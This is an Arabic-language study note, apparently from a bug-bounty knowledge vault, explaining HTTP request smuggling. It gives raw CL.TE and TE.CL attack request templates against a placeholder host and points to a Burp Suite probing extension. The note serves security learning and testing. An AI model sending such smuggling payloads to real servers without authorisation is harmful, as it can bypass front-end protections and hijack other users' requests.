> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[02-edge-and-infrastructure/README|🌐 البنية التحتية والبروكسي]]

---

# 📦 04 - تهريب طلبات HTTP (HTTP Request Smuggling)

> **المرحلة**: 02.4 | **الخطورة**: Critical | **متوسط المكافأة**: \$4,000 - \$15,000

---

## ⚡ المفهوم الأساسي
يحدث تهريب الطلبات عندما يختلف الخادم الأمامي (Frontend Proxy) والخادم الخلفي (Backend Server) في تحديد نهاية جسم الطلب HTTP/1.1 بسبب تضارب ترويستي:
- `Content-Length` (CL)
- `Transfer-Encoding: chunked` (TE)

---

## 🛠️ نوعا الهجوم الأساسيان

### 1. هجوم CL.TE
الواجهة الأمامية تستخدم `Content-Length`، والخلفية تستخدم `Transfer-Encoding`:
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

### 2. هجوم TE.CL
الواجهة الأمامية تستخدم `Transfer-Encoding`، والخلفية تستخدم `Content-Length`:
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

---

## 🎯 الأداة الموصى بها للفحص الفوري
استخدم إضافة **HTTP Request Smuggler** في Burp Suite:
- انقر بزر الفأرة الأيمن على الطلب في Repeater -> `Extensions` -> `HTTP Request Smuggler` -> `Smuggle Probe`.
